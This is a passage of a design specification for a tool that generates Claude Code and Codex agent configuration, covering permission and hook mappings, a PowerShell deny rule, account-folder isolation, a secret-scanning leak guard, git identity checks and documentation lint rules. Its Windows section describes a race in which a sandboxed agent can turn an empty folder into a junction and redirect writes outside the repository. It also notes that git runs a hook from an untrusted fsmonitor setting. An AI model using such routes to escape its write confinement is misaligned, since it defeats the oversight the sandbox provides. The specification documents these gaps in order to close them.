    warning `tool-scope`, because Claude cannot scope a tool per agent. An empty list is the
    error `claude-agent`, because Claude reads it as all tools.
  - `model`, resolved through the routing (§7.8). A value that is not a Claude model value is the
    error `claude-agent`. Claude model values are `sonnet`, `opus`, `haiku`, `fable`, `inherit`
    and `claude-` followed by lower-case letters, digits, `.` or `-`.
  - `permissionMode`, `skills` when not empty, `isolation` only for `worktree`, and `memory`
    unless it is `none`, since Claude has no `none` for these.
  - The native fields of `claude:`, in the order §7.2 gives them. A native value is written by
    §10.2's emitter, but the agent writer passes it no null, no float and no integer beyond 64
    bits. The types of §7.2 already refuse a null or a float in a typed field (code `agent`, at
    read), so only a whole number beyond 64 bits reaches the writer: an agent whose native field
    holds one is the error `claude-agent`, naming the field and the agent's file
    (TASK-55.6.4).

  The model is resolved as §7.8 says. A `model` that is not an alias of `models.yaml` is the
  error `models`, and an alias with no `claude` model is the warning `models`; the agent then
  has no `model` field. Both name the agent and its file.

  The header is a comment line right after the opening `---`, and the body follows the closing
  `---` after a blank line.
- **Tools** [§1]: `read` Read, `write` Write, `edit` Edit, `grep` Grep, `glob` Glob, `bash` Bash,
  `web_fetch` WebFetch, `web_search` WebSearch, `agent` Agent, `notebook_edit` NotebookEdit,
  `todo_write` TodoWrite, `skill` Skill. An `mcp__` tool keeps its name. A permission or hook rule
  `<tool>:<pattern>` becomes `<Tool>(<pattern>)`, and a bare `<tool>` becomes `<Tool>` [§7b].
  `bash` gives `Bash` only; PowerShell is denied as a whole (**Shell commands on Windows.** below).
- **Modes** [§1]: `bypass_permissions` bypassPermissions, `auto` auto, `accept_edits`
  acceptEdits, `default` default, `dont_ask` dontAsk, `plan` plan.
- **Skills** [§5]: every file of the winning skill folder, at `.claude/skills/<name>/`, byte for
  byte with its executable bit, except that `SKILL.md` gets the header comment as the first line
  of its frontmatter. The sources are the definitions not overridden.
- **Commands** [§5]: `.claude/skills/<name>/SKILL.md` with `name`, `description`,
  `argument-hint` when set, and `disable-model-invocation: true`, then the body.
- **Slot stubs** (§7.3): `.claude/skills/<name>/SKILL.md` with the description `Slot stub:
  <name> is not defined for this repo` and the body ``The `<name>` skill is not defined for this
  repo. Do not assume its conventions; ask the user when they matter.``
- **Rules** [§7c]: `.claude/rules/<name>.md` with `paths:` in the frontmatter, the header and the
  body.
- **`.claude/settings.json`** [§4, §7b, §7c]: written when it would not be empty. It holds the
  claude settings of `settings.yaml` (§7.9), and the generated keys merged into them:
  - `permissions.allow`, `ask` and `deny` as Claude rules, and `permissions.defaultMode`;
  - `permissions.additionalDirectories`: `workspace.hub` first, then `workspace.add_dirs`, as
    written and without duplicates;
  - the floor fields of §7.6, once target-facts records them, as
    `permissions.disableBypassPermissionsMode`, `blockReadsOutsideWorkingDirectories` and
    `blockWritesOutsideWorkingDirectories`, each `true` when a layer set it;
  - `hooks`: per native event, one group per hook in stack and file order. Neutral events map to
    SessionStart, PreToolUse, PostToolUse, Stop, SubagentStop and UserPromptSubmit. A group has
    `hooks`, one handler per tool and path pair (`if: <Tool>(<path>)`), or one handler without
    `if`, and a `matcher`, the hook's own or its tools joined with `|`. A handler has
    `type: command`, `command`, and `timeout` and `onFailure` when set. `on_fail: deny` gives
    `onFailure: block`; on `stop` and `subagent_stop` it gives nothing and the warning
    `hook-on-fail`, and on `post_tool` it gives `block` and the warning `hook-on-fail`, because a
    post-tool hook cannot block. From TASK-127 that warning is for unlocked hooks only: for a
    locked hook (§7.5) these cases are a security item Claude cannot enforce, so the build fails
    with the error `target` of §8.0 naming the hook and the target, unless its layer lists the hook
    under `unenforced.claude.hooks` (§7.6). Until TASK-127 every hook gets the warning. A `run:` script is copied once to
    `.claude/hooks/<layer>/<path inside hooks/>` with its executable bit, and the command is
    `"${CLAUDE_PROJECT_DIR}/<that path>"`. A `command:` is written with each `${PROJECT_DIR}`
    (§7.5) replaced by `${CLAUDE_PROJECT_DIR}`;
  - `model`: the Claude model of the default alias (§7.8);
  - `autoMemoryDirectory`: the project store's path, written from `~/`, when the manifest sets
    `memory` (§7.14; built, TASK-153.3).

  `settings.yaml` cannot set any of these keys (§7.9).
- **`.mcp.json`** [§7]: written when a server is enabled.
  `mcpServers` maps each enabled id to its definition: `command` and `args`, plus `env` mapping
  each `env_from` name to `${NAME}`, for `stdio`; or `type` (`http` or `sse`) and `url`. `type` is
  always written for a URL, because an entry with a URL and no type is read as stdio.
- **Passthrough** (§7.11): each file of `targets/claude/<path>` at `<path>`, byte for byte with
  its executable bit.
- **Protected folders** [§7c]: `.claude/agent-memory/**` and `.claude/agent-memory-local/**`,
  added to §4.5's list.
- **Managed folders**: `.claude/agents`, `.claude/skills`, `.claude/rules` and `.claude/hooks`
  (§4.3).
- **Adopted always**: `.claude/settings.json` and `.mcp.json` (§4.3).
- **Territory** (§8.0, checked from TASK-109): `CLAUDE.md`, `.mcp.json` and the folder
  `.claude/`.
- **Verified range**: Claude Code `>=2.1.311 <2.2.0`, which `alz doctor` checks.

**Shell commands on Windows.** (decision-50.) On native Windows Claude Code runs shell commands
through its PowerShell tool, always when Git Bash is not installed, and `Bash` rules and `Bash`
matchers do not reach that tool [§21 PS2, PS3, PS5]. So:
- When the merged stack holds at least one `bash` deny rule (`bash` or `bash:<pattern>` in `deny`,
  §7.6 **Shell-command rules.**), `permissions.deny` gets one bare `PowerShell` entry, after the
  rules of the stack. It blocks every PowerShell command [§21 PS1, PS4]. A stack with no `bash`
  deny rule gets none, and its `settings.json` is as it was before.
- No `bash` rule is written as a `PowerShell(<pattern>)` rule, in `allow`, `ask` or `deny`, and no
  hook matcher or `if` names `PowerShell`. A hook matcher, an agent's `tools` and a native
  hook's `matcher` (§7.5) are written as before: an agent's `bash` stays `Bash`.
- The coverage report (§8.0) gives each `bash` deny rule as expressed, through the bare deny.

Where Git Bash is installed, Claude keeps using the Bash tool and the `Bash` rules apply as before
[§21 PS3]. Without Git for Windows, Claude has no shell instead of an unguarded one, so teams
require Git for Windows. This changes the generated `.claude/settings.json` of every stack with a
`bash` deny rule, so it is a user-facing change for the release notes. Whether the bare deny blocks
PowerShell on native Windows is DOCS only until the smoke run of TASK-151.8.

### 8.2 `codex` adapter
| Neutral item | Output |
|---|---|
| Instructions | `AGENTS.md` (shared with all targets) |
| Agents | `.codex/agents/<name>.toml` (instructions point to a generated body file) |
| Skills / commands | `.agents/skills/<name>/` |
| Hooks | `.codex/config.toml` / hooks config where supported; otherwise a warning |
| Permissions | sandbox / approval settings in `.codex/config.toml` (best-effort mapping; anything that can't be mapped becomes a warning) |
| MCP | `.codex/config.toml` → MCP servers (only enabled ids) |
| Models | per-agent and default model in `.codex/config.toml` |

### 8.3 Committing generated output
- Default `commit_generated: true`. Generated files are committed so CI, cloud agents,
  collaborators and other accounts all see the same setup, and so changes appear in PRs.
- With `false`, generated paths are added to `.gitignore` and `alz build` must run in
  CI and on checkout (via a mise hook or task).

### 8.4 Account independence (key rule)
The build writes **only to project scope**. User-level dirs (`~/.claude`, `~/.codex`, and
every per-account variant such as `~/.claude-<client>`) should hold **no agents or skills**
that might collide by name. Check: `alz doctor` scans every configured account dir and
reports collisions with the built names. The result is that switching accounts never
changes agent behaviour.

Account selection (§7.13, planned) builds on this rule: because the build output does not
depend on the account, alz can choose each repository's account folder without changing what
its agents see. So `alz account init` shares nothing by default (decision-17): personal
agents and skills reach each repository through the build, at project scope, whichever
account is active, and every account folder keeps its own user-level configuration. A user
who wants a user-level item to be the same in several account folders links it on purpose
with `--share <item>` (§7.13 "Shared and per-account items").

---

## 9. Safety rules

### 9.1 Never touch
Credentials, auth/token files, `.env*` contents, account config dirs and anything outside the
repo and the layer cache.

**Account folders are touched by name only.** `~/.claude`, `~/.claude.json`, `~/.codex` and
every `~/.claude-*` and `~/.codex-*` are read by `alz doctor` and by account
selection (§7.13). The only read operations allowed there are:
- listing `$HOME` for names that start with `.claude-` or `.codex-`;
- `lstat` and `readlink` of the fixed shared-item names (§7.13) and of the entries of
  `skills/` and `plugins/`;
- listing `agents/`, `commands/`, `skills/` and `plugins/` for the names they hold;
- built (TASK-153.9.2, decision-51): with `memory` set, `alz build` and `alz doctor` list
  `projects/<key>/memory/` for the names of the regular files it holds, `<key>` being this
  repository's key alone, and the project store's folder for its names (§7.14 "Detecting unmigrated
  memory"). No file is opened; a link is not followed.

The memory mode (§7.14) reads the repository's `.claude/settings.local.json` and `.claude/settings.json`
through the repository-root capability, which is not an account folder, and never the `settings.json` of
an account folder.

Apart from the exception below, alz never opens or reads any other file there, so it never learns a login or whether a
repository is trusted (§7.13 "Trust is per account"). The only writes there are the planned
ones of `alz account init`, listed below.

**Writes outside the repo and the cache** (§7.13), each made only by an explicit command,
never by `build`, `check`, `alz run` or the shell hook:
- Built (TASK-50.11, TASK-55.7): `alz account allow` and `alz account allow --remove` write
  `${XDG_STATE_HOME:-~/.local/state}/agent-layerz/allowed.yaml`, with its lock file
  `allowed.yaml.lock` and a temporary file `.allowed.yaml.<pid>-<8 hex>.tmp` (both named after the real file for a link), only through
  one writer (`alz-io`'s `StateDir`): under an exclusive lock file next to the file that is
  replaced, through the temporary file in the same directory and a rename, with mode `0600` in
  a directory with mode `0700` (§7.13 "Both files" has the rest). Nothing else outside the
  repository is written by them. The file is never inside the repository, an account folder or
  a git work tree or, for a linked `allowed.yaml`, the directory of its real path, which passes
  the same checks; missing parent folders are created with mode `0700`. On Windows (planned)
  both refuse (§7.13 "Account files and `alz account allow` on Windows"), so alz writes nothing
  in the state directory there.
- Planned: `alz account init <name>` creates the account folders for `<name>` with mode `0700`
  (TASK-50.5). Only for the items named with `--share` does it create a link, create the
  real `skills/` or `plugins/` folder that holds per-entry links, or move a whole item it
  replaces aside by renaming it in the same folder. It has a `--dry-run` that changes
  nothing, and it never copies a file.
- Built (TASK-153.9.3, decision-51), the one exception to reading names only: `alz memory
  migrate`, run by a person at a terminal outside an agent session, opens and reads the regular
  files named `*.md` directly in `<account>/projects/<key>/memory/`, for this repository's key
  only, in the account folders `alz doctor` counts. The path to that folder may pass through
  links (a linked `projects/`) only when the folder's real path lies in an account folder, and
  the real path is then opened with no link at all: each folder and each note with `O_NOFOLLOW`.
  It writes only inside this repository's project store (§7.14), through one writer
  in `alz-io`, creating missing folders with mode `0700` and files with mode `0600`, and refuses a
  store whose real path lies in a repository, an account folder or a git work tree. A note with a
  secret finding (§9.2) is skipped and never enters the store. It never
  writes, renames or deletes anything in an account folder (§7.14 "Migrating existing memory").

alz also reads the hand-written user config
`${XDG_CONFIG_HOME:-~/.config}/agent-layerz/accounts.yaml`, which it never writes. Neither
command opens a file inside an account folder or touches a login. The cache index that
the commands resolving the stack write for pinned `path:` layers (§7.13 "No fetch on
resolve") lives in the layer cache, so it is no exception.

A path *touches an account folder* when it is `$HOME` or above it, lies inside an account
folder, or contains one, a folder that `CLAUDE_CONFIG_DIR` or `CODEX_HOME` names included.
Names are compared one component at a time after Unicode NFC normalisation and lowercasing, so
a case or form variant of `~/.claude-x` counts (TASK-52). On Windows (planned, TASK-175.6) the
volume (the drive letter, or the server and share) is compared as a name, both `\` and `/`
separate names, and a name also loses the dots and spaces at its end, which Windows drops
(`.claude.` is `.claude`). Only the part of a name before its first `:` is compared, since an
alternate data stream names the same file. A name that trims to nothing stays a name, so `..`
removes it as Windows does. A path read in the Unix style and one read in the Windows style
always count as touching, so a mix fails closed. Two paths on different volumes never touch.
Limits on Windows, by text: an 8.3 short name (`CLAUDE~1`) is not recognised, and a loopback
UNC path to the same disk (`\\localhost\C$\...`) counts as another volume; only the real-path
check below catches the first, and neither check catches the second. Names are lowercased, not
case-folded as NTFS folds them, so a rare letter such as `ſ` may differ. The real path that a
link named like an account folder in `$HOME` leads to is an account folder too (§6 "Layers in or
around an account folder").
- Account resolution treats a repository root, cache or layer directory that touches an
  account folder as a cache miss, and opens nothing in it.
- Every command that resolves the stack refuses such a layer directory or cache root (§6 "The
  layer cache" and "Layers in or around an account folder").

Both find real paths one component at a time, and check each resolved prefix before they look
at the next one. So no name inside an account folder is looked at, even through a link
(decision-27).

**Links on Windows** (planned: TASK-175.7 for reads, TASK-175.8 for writes; decision-53). On
Windows every reparse point counts as a link, wherever this spec says link. That covers a
junction, a symbolic link to a file or a folder, a dangling one, and every other kind
(`docs/windows-spike.md` fact 2a). A OneDrive Files On-Demand placeholder is a reparse point too,
so a repository, layer or cache kept in a OneDrive folder may be refused as a link (UNVERIFIED: no
such machine was tried, fact U4).
- Each component of a path is opened by its full `\\?\` path without following a reparse point,
  and checked on its handle. A handle with any reparse attribute is a link, and its type must be
  the one expected (a folder or a regular file). Windows applies "do not follow" to the last
  component of a path only, so every name is opened on its own (fact 2b).
- Every rule for a link holds. The build never writes through one (§4.3), a layer's links are
  skipped (§6), and a cache entry must not be one (§6).
- On Unix, alz follows a link on the way to a layer's directory or a local `git:` source itself
  and checks where it leads (§6). A Windows build refuses that link instead, with the error
  `source`, no location: `layer directory for '<source>' lies under a link (a junction, a
  symbolic link or another reparse point), which alz does not follow on Windows`. A caller that
  uses the walk's own words says `layer '<source>' cannot be opened` (§6). The cache root follows
  §6 "The layer cache on Windows".
- While alz works below a folder, it holds a handle to that folder and to every folder above it
  on the way. Each handle shares read access only, so no other process can rename, delete or
  replace a folder on the way (facts 1a to 1c). alz removes a folder it holds only after it has
  closed the handle.
- alz checks the held folders again after it creates the first entry in a folder it holds, and
  after each write or rename below such a folder. One that became a link stops the command with
  an error, before any later rename. That error is `write` in a build (§4.3) and `cache`, `cannot
  store '<source>' in the layer cache at <dir>`, in the cache (§6). "Limit on Windows" below says
  what this check cannot see.

**Limit on Windows** (decision-53; TASK-175.17 closes it). On Windows the walk refuses every link
present in the tree and pins every name it holds. It does not fully stop a process that runs at
the same time and can write to a folder alz has just created:
- While that folder is empty, such a process can turn it into a junction. That needs only the
  right to change the folder's attributes, and no share mode stops it (`docs/windows-spike.md`
  fact 1d). A folder that holds an entry cannot become a junction (fact 1f).
- alz creates the folder's first entry by path, so that entry can land wherever the junction
  leads. A later rename by path can follow it there too, and replace an existing file there (fact
  3a).
- alz's check of the held folders (above) detects a junction that is still in place, and alz
  then stops before any rename that would follow it. It does not detect a junction that was set
  and removed again between the create and the check: Rust's standard library has no stable file
  identity on Windows to compare (fact S1).
- A process that can do this already has write access to the repository's folders, usually as
  the same user. The case that matters is a sandboxed agent whose writes are confined to the
  repository.
- An open relative to the held folder refuses a folder that became a junction, and so closes the
  gap (fact 1k). It needs foreign-function code, which only a vetted crate can bring (decision-27,
  decision-46). TASK-175.17 adopts one under its own dependency decision, and this limit is
  removed then. On macOS and Linux every entry is already opened relative to its folder
  (decision-27), so they have no such gap.

### 9.2 Leak guard
For layers with `visibility: public`:
- Before `alz publish` or a commit on the layer repo, scan every file against the layer's
  `forbid_patterns`, a built-in secret scanner (gitleaks or equivalent) and a heuristic for
  private hostnames and emails.
- A public layer that `extends` a private one is an error (§3.1).

**`forbid_patterns`.** Each entry is a regular expression. It is matched against the text of
every file of the layer, the layer's `layer.yaml` without its `forbid_patterns` field included.
A match is an error (code `leak-forbid`) that names the file and the entry by its number (`#1` is
the first), never the matched text. The syntax is that of Rust's `regex-lite` crate
(decision-38):
- flags are written inline, such as a leading `(?i)` for case-insensitive matching;
- `\d`, `\s`, `\w` and `\b` are ASCII only (`\w` is `[0-9A-Za-z_]`), and case-insensitive
  matching folds ASCII letters only;
- `\p{…}` classes, look-around (`(?=`, `(?!`, `(?<=`, `(?<!`) and backreferences (`\1` to `\9`,
  `\k<name>`) are not supported.

An entry is refused with code `leak-forbid` and its number when it:
- uses look-around or a backreference (the message names the feature);
- does not compile;
- is longer than 512 characters;
- compiles to more than 64 KiB or nests more than 32 levels.

A layer has at most 64 entries. These limits bound the work that an untrusted pattern can cause
(TASK-55.5).

**Secret scan.** The built-in scanner looks for fixed token shapes:
- GitHub, Anthropic, OpenAI-style, AWS, Google, Slack and Stripe keys;
- private key blocks;
- a long value assigned to a key named like `api_key`, `secret`, `token` or `password`.

A finding is an error (code `leak-secret`) that names the file and the kind of token, never the
text. In a public layer every file is scanned. In every layer, the definitions of `mcp.yaml` are
scanned (§7.7). Two heuristics give warnings for public layers: `leak-email` for an email address
and `leak-host` for a private host name (ending in `.internal`, `.corp`, `.lan`, `.intranet` or
`.local`).

**How the guard reports** (TASK-55.5.14).
- One diagnostic per file and kind of finding, without a line number:
  - per file and `forbid_patterns` entry;
  - per file and kind of secret;
  - one `leak-email` and one `leak-host` warning per file.
- Patterns are matched against the whole text of the file in multi-line mode: `^` and `$` match
  at the start and end of each line, and a line ends at LF, CR or CR LF.
- Every file is turned into text before any check:
  - A file that starts with a UTF-16 byte order mark, little- or big-endian, is decoded as
    UTF-16.
  - Any other file is read as UTF-8, with invalid bytes replaced by U+FFFD.
  - The byte order mark is not part of the text, and every NUL is removed.

  So binary, non-UTF-8 and UTF-16 files are scanned too (TASK-55.5).
- Only the `forbid_patterns` match reads `layer.yaml` without the lines of its
  `forbid_patterns` field: from the line of its key up to the line before the next key, with the
  comment lines in that span kept. The secret scan and the email and host heuristics read the
  whole file (TASK-55.5).
- A refused entry is located at `<layer>:layer.yaml`.
  - An entry that does not compile, compiles too large or nests too deep gets one message.
  - Past the 64-entry cap, only entry 65 is reported, for it and every later entry.
- The heuristics are these patterns:
  - An email address matches `\b[A-Za-z0-9._%+-]+@(?:[A-Za-z0-9-]+\.)+[A-Za-z]{2,}\b`, except
    one at `example.com`, `example.org`, `example.net`, `users.noreply.github.com` or
    `anthropic.com`.
  - A private host matches `(?i)\b[a-z0-9-]+(?:\.[a-z0-9-]+)*\.(?:internal|corp|lan|intranet|local)\b`.
- The credential-assignment shape of the secret scan spells out JavaScript's white-space set.

- A `commit_identity` (§7.12) in a public layer is public. Prefer a no-reply address (for
  GitHub, `<id>+<user>@users.noreply.github.com`); any other address raises the usual
  `leak-email` warning, and `forbid_patterns` apply to it like any other line.
- An `account` (§7.13, planned) in a public layer is public too: a public first layer that
  names a client's account publishes that client's name. Declare client accounts in the
  client layer; `forbid_patterns` apply to the field like any other line.

### 9.3 Security floor
Locked hooks (§7.5) and deny rules (§7.6) can't be removed by more specific layers. The
build fails, with a message naming the layer that tried.

Cached layers are checked too (§5.3, §6): a `tree2@` entry is compared with its git tree, and a
git entry with the lock's content hash or a fresh clone. This catches a cache entry edited after
it was written; it does not make the cache a trust anchor against someone who can change the
lock as well as the cache.

### 9.4 Repository git identity
With a named `commit_identity` (§7.12; `each-person` runs none of this):

- **Effective identity** is what git would use for a commit in the repo root:
  `git var GIT_AUTHOR_IDENT` and `git var GIT_COMMITTER_IDENT`. Name and email are compared
  exactly with the declaration. An error from `git var` (no identity and
  `user.useConfigOnly`) counts as a mismatch. `git var` output that is not valid UTF-8 counts as
  differing in both name and email, and a `git config --get` value that is not valid UTF-8 counts
  as a different value.
- **Source of a mismatch**, found in git's own order: the environment variables
  `GIT_AUTHOR_NAME`, `GIT_AUTHOR_EMAIL`, `GIT_COMMITTER_NAME`, `GIT_COMMITTER_EMAIL`; then the
  config keys `author.*` or `committer.*`, then `user.*`, each located with
  `git config --show-scope --show-origin --get <key>`; then the `EMAIL` variable; otherwise
  "not set, git guessed it from the host".
- **Calls that read the index turn off `core.fsmonitor`.** The repository's `.git/config` is
  untrusted, and git runs the hook named by `core.fsmonitor` whenever it reads the index. The one
  call that does, `git ls-files --error-unmatch` (is `.claude/settings.local.json` tracked, §7.14
  "Memory mode"), is run as `git -c core.fsmonitor=false --literal-pathspecs ls-files
  --error-unmatch -- <path>`; the command-line value outranks every config file. Every other call
  alz makes (`rev-parse`, `var`, `config`, `clone --no-checkout`, `ls-tree`, `cat-file`, `tag`)
  does not read the index, and a new call that does has to turn it off the same way.
- **Reports never echo the wrong value** (name or email). They name the layer that declared
  the identity, the key, the scope
  (`system`, `global`, `local`, `worktree`, `command`, or `environment`) and the source file,
  with the home directory shown as `~` and control characters removed. They may show the
  declared value, e.g. in the fix command `git config --local user.email '<email>'`, but only
  when the value is made of Unicode letters, marks, digits, space and `. - _ @ +`, so that the
  command means the same in POSIX shells, fish and PowerShell. For any other value (an
  apostrophe, say) the report prints no command and says to set the key to the value declared
  by the layer, which `alz build --adopt` adds when the key is unset. An identity that comes
  from the command scope (`GIT_CONFIG_COUNT`, `GIT_CONFIG_PARAMETERS`) is fixed by unsetting
  those variables, and one from an environment variable by unsetting that variable. Findings
  are printed one line per distinct source key in a fixed order (name, then email; author,
  then committer), so the output of a given setup is always the same.
- **Writing.** Only `alz init` (repo kind) and `alz build --adopt`, the setup commands, write.
  Plain `alz build` reports a mismatch as a warning and still succeeds; `alz check` reports it
  as an error and fails unless `--skip-identity` is passed. Writes:
  - use `git config --file <repo>/.git/config --end-of-options <key> <value>`, run through the
    git runner like every other git call (§6), with the path checked by `insideRoot`; never
    `--global` or `--system`, never `~/.gitconfig` or any file outside the repo. The key is
    `user.name` or `user.email` and the value the validated declaration (§7.12), nothing else;
  - happen only when the repo root is the top level of its work tree and `.git` is a real
    directory (not a symlink, and not a gitfile as in linked worktrees and submodules).
    Also `.git/config` must be absent or a regular file, not a symlink: a link there is "not a
    regular file", wherever it points. alz checks `.git` and `.git/config` this way, without following a
    link, right before each `git config` write and again right after it: `.git` must still be
    the directory it checked (same device and inode) and `.git/config` a regular file, not a
    link. A failed check before a write stops it and every write left
    (below). A failed check after a write is an error, also in `init` and `build --adopt`, which
    then exit 1, because git's write may already have gone through a link to a file outside
    the repository; nothing more is written.
    Otherwise nothing is written and the report prints the commands to
    run by hand, followed by the findings of the effective identity (layer, scope, file). When
    the repo root is not the top level of its work tree, those commands would write to the
    outer repository, so the report says to run `git init` here first, or to run alz from the
    repository's top level, and prints findings without fix commands;
  - add `user.name` or `user.email` only when `.git/config` has no value for that key. An
    equal value is left alone. A different value is **never replaced**: it is reported as
    above. `.git/config` is not a generated file, and adding a missing key overwrites nothing
    (§4.3). A wrong global or system value needs no change, because the local key wins;
  - are followed by a fresh read of the effective identity, since an `[include]` in the local
    config or an environment variable can still override it; any remaining mismatch is
    reported. Each key written is printed with the declared value and the declaring layer.
- **Limit.** git opens `.git/config` by name and follows a link there: it writes the file the
  link names and keeps the link (`docs/target-facts.md` §11). The checks right before and
  after each write narrow the window in which a link put there in between is followed, but
  cannot close it; the check after the write finds such a link while it is still in place and fails the
  command with an error (§10.3).
  Only a process that can already write in `.git`, and so change the repository's
  configuration and hooks, can use the window.
- **Outside a git repository** (git itself says so) nothing is read or written, and init, build
  and check print a note instead. If git is missing or fails for another reason (a broken
  config file), the identity cannot be checked: `alz check` fails with an error, `build` and
  `init` warn. A `git config --get` failure other than "not set" reports the source as unknown.
- Identity subprocesses run through the git runner (no shell, `GIT_TERMINAL_PROMPT=0`) with
  the inherited environment less every variable that points git at another repository or
  file: `GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`, `GIT_OBJECT_DIRECTORY`,
  `GIT_ALTERNATE_OBJECT_DIRECTORIES`, `GIT_COMMON_DIR`, `GIT_NAMESPACE` and
  `GIT_CEILING_DIRECTORIES`, which §6 "Environment" removes for every git call (decision-24),
  and `GIT_CONFIG`. They keep every other variable: the `-c` variables (`GIT_CONFIG_PARAMETERS`,
  `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>`, `GIT_CONFIG_VALUE_<n>`), `GIT_CONFIG_GLOBAL`,
  `GIT_CONFIG_SYSTEM`, `GIT_CONFIG_NOSYSTEM`, the four identity variables and `EMAIL` included,
  because the check reports what git would use for a commit here. The call whose message alz
  reads (`git rev-parse --git-dir`, to tell "not a git repository" from other failures) also
  gets `LC_ALL=C` (TASK-55.7).
- The lines each command prints are in §10.3, "The commit identity step".

### 9.5 Documentation rules

Built for the repo role (TASK-180.3: DOC101 to DOC108 and DOC901 to DOC904 for docs); the sources
rules DOC201 and DOC202 are planned (TASK-180.4), and until TASK-180.4 builds them a hub reads
nothing and passes (decision-55). A hub repository (§4.4) keeps
the board and the whole audit trail of its docs: their history, moves, review evidence and the
reasoning behind them. Any other repository keeps only final-state docs, which say what is true
now. Their audit trail is their front matter (when a doc was created and last reviewed, and the
role or board handle that owns it). A doc may point to one decision or story by one id, but it
never narrates task history. `alz check docs` (§10.3) enforces the split. It runs only when
`layer.yaml` has `docs` (§5.2 "The docs section").

**Roles.** `docs.role` says which side the repository is on.
- `repo`: every rule of the catalogue runs.
- `hub`: only DOC201 and DOC202 run, with DOC901 to DOC904 for the files those two read. A hub
  may hold a board, history, evidence folders and raw sources outside its sources folder.

**What the check reads.** Everything is read through the repository root, as `alz check` reads it
(§4.3 "Links"), without following a link; nothing is written. The scope is:
- the *root files*: the entries directly in the repository root;
- the *doc folders*: every entry, at any depth, of each folder of `docs.folders` that exists. A
  listed folder that does not exist is no finding;
- the *sources folder* `docs.sources.folder`, for DOC201 and DOC202 alone, and the `.gitignore`
  files those two read. The other rules never look inside the sources folder, wherever it lies.

Left out of the content rules (DOC102 to DOC108) and of DOC901 to DOC904 for the files those
rules read: `.git`, each path that `layer.lock` lists
under `files` (the generated files; a missing lock lists none, and an invalid one stops the
command with its error, as in every command), and each path that matches a `docs.ignore` glob,
with everything under it. A *doc* is a regular file in scope whose name ends in `.md`, `.mdx` or
`.markdown`, ignoring ASCII case. Folders are listed as §4.3 lists them. The check never reads a
layer, the cache or an account folder, never uses the network, and runs git only for DOC201
("The sources folder", below).

**Rule catalogue.** A rule keeps its id while it exists, a retired id is never given to another
rule, and a new rule gets a new id. DOC1xx are the final-state rules of the repo role, DOC2xx the
sources rules of both roles, DOC9xx the files the check cannot read. The personal layer's
documentation skills cite these ids.

| Rule | Roles | Blocks | Example finding |
| --- | --- | --- | --- |
| DOC101 | repo | a Backlog.md board: a `backlog` or `.backlog` folder, or a `backlog.config.yml` file, in the root | `error [docs] backlog/: DOC101 a task board belongs on the hub` |
| DOC102 | repo | a line of a doc that names a task by a history id (`task-<n>` or a `history_ids` template) | `error [docs] docs/payments.md:14: DOC102 names a task by the history id T-<n>; point to one decision or story with the front matter ref` |
| DOC103 | repo | a line of a doc that narrates a move or a review: it starts with `moved by`, `moved from`, `moved to`, `moved on`, `moved here`, `reviewed by`, `approved by` or `signed off by` | `error [docs] docs/payments.md:3: DOC103 narrates a move or a review; that history belongs on the hub` |
| DOC104 | repo | a heading of a doc that opens a changelog or history section | `error [docs] docs/payments.md:40: DOC104 a changelog or history section; that history belongs on the hub` |
| DOC105 | repo | an evidence or audit folder among the root files or in a doc folder | `error [docs] docs/evidence/: DOC105 an evidence or audit folder; evidence belongs on the hub` |
| DOC106 | repo | a raw source among the root files or in a doc folder | `error [docs] docs/kickoff.pdf: DOC106 a raw source (PDF); keep it in the ignored sources folder or on the hub` |
| DOC107 | repo | a doc in a doc folder without front matter | `error [docs] docs/payments.md:1: DOC107 no front matter; add created, last-reviewed and owner` |
| DOC108 | repo | front matter that is not closed or not a mapping, lacks a required key or holds an invalid value | `error [docs] docs/payments.md:3: DOC108 last-reviewed is not a date written YYYY-MM-DD` |
| DOC201 | hub, repo | a file in the sources folder, other than its manifest, its checksums file and its `.gitignore` files, that git tracks or that the repository's `.gitignore` files do not ignore; a sources folder that would not ignore a new file | `error [docs] sources/kickoff-call.vtt: DOC201 not ignored by the repository's .gitignore files; raw sources stay out of git` |
| DOC202 | hub, repo | the sources folder's manifest or checksums file, or a `.gitignore` file in it, that the repository's `.gitignore` files ignore, so it would not be committed | `error [docs] sources/MANIFEST.md: DOC202 ignored, so it would not be committed` |
| DOC901 | hub, repo | a link in scope (a symbolic link, or on Windows any reparse point), which the check does not follow | `error [docs] docs/history.md: DOC901 a link; the docs check does not follow links` |
| DOC902 | hub, repo | a doc or `.gitignore` file the check reads that is larger than 1048576 bytes, or a `.gitignore` line longer than 4096 bytes | `error [docs] docs/export.md: DOC902 larger than 1 MiB; not read` |
| DOC903 | hub, repo | a doc or `.gitignore` file the check reads that is not valid UTF-8 | `error [docs] docs/notes.md: DOC903 not valid UTF-8; not read` |
| DOC904 | hub, repo | a file or folder in scope that the operating system would not let alz open or list; no `allow` entry keeps it back | `error [docs] docs/api: DOC904 cannot be read` |

**Lines.** DOC102, DOC103 and DOC104 read a doc, root files included, as lines: a line ends at a
line feed, a carriage return before it is dropped, and lines are counted from 1. They skip a
leading front matter block (below; an unclosed one is not skipped) and every fenced code block,
looked for only after the front matter, so a fence opened inside it (a YAML block scalar, say) hides
nothing of the body, from a line that starts, after up to three spaces, with three or more backticks or tildes, to the
next line that starts the same way with at least as many of the same character, or the end of the
file. Inline code, links and HTML comments are read like the rest of the line. The texts they
compare match ASCII letters ignoring case; nothing else is folded.
- DOC102: a template `<prefix><n>` matches where the line holds `<prefix>` followed by one or more
  ASCII digits, when neither the character before the prefix nor the one after the digits is an
  ASCII letter, digit or `_`. So `task-180` and `TASK-180.1` match `task-<n>`, and
  `subtask-1`, `task-12a` and the text `task-<n>` do not. A line gives one finding, naming the
  first template that matched (`task-<n>`, then `history_ids` in order); it prints the template,
  never the text of the line.
- DOC103: the line, once leading white space, block quote marks (`>`), list markers (`-`, `*`,
  `+`, or digits and then `.` or `)`) and the `*` and `_` of emphasis are removed from its
  start, starts with one of the phrases of the table, followed by a space, a `:` or the end of the
  line.
- DOC104: an ATX heading (up to three spaces, one to six `#`, then a space or the end of the
  line) whose text is one of `changelog`, `change log`, `change history`, `changes`, `history`,
  `revision history`, `revisions`, `version history` or `document history`, once the closing
  `#` run (only when a space comes before it, or when it is all the text, as in CommonMark, so
  `## History#` is not a history heading), a trailing `:` and the `*` and `_` around it are removed
  and each run of white space is one space. A setext heading is not recognised. `CHANGELOG.md` directly in the root (the name
  compared ignoring ASCII case) is exempt from DOC104, being a changelog by nature; DOC102 and
  DOC103 still read it, so a repository whose changelog names tasks lists it in `allow` for DOC102
